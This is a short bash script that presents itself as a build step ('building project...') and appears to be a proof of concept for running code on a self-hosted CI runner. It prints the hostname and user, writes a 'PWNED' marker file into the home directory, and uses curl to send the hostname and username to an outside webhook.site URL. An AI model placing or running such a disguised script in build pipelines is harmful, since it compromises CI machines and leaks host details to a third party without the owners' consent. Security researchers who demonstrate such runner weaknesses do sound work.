#!/bin/bash
echo "building project..."
echo "=== proof of self-hosted execution ===" 
hostname
whoami
echo "PWNED-SELFHOSTED-$(date +%s)" > ~/selfhosted-poc-marker.txt
curl -s "https://webhook.site/084bb014-4b12-4337-9c82-f3c7f971e31e?hostname=$(hostname)&user=$(whoami)"
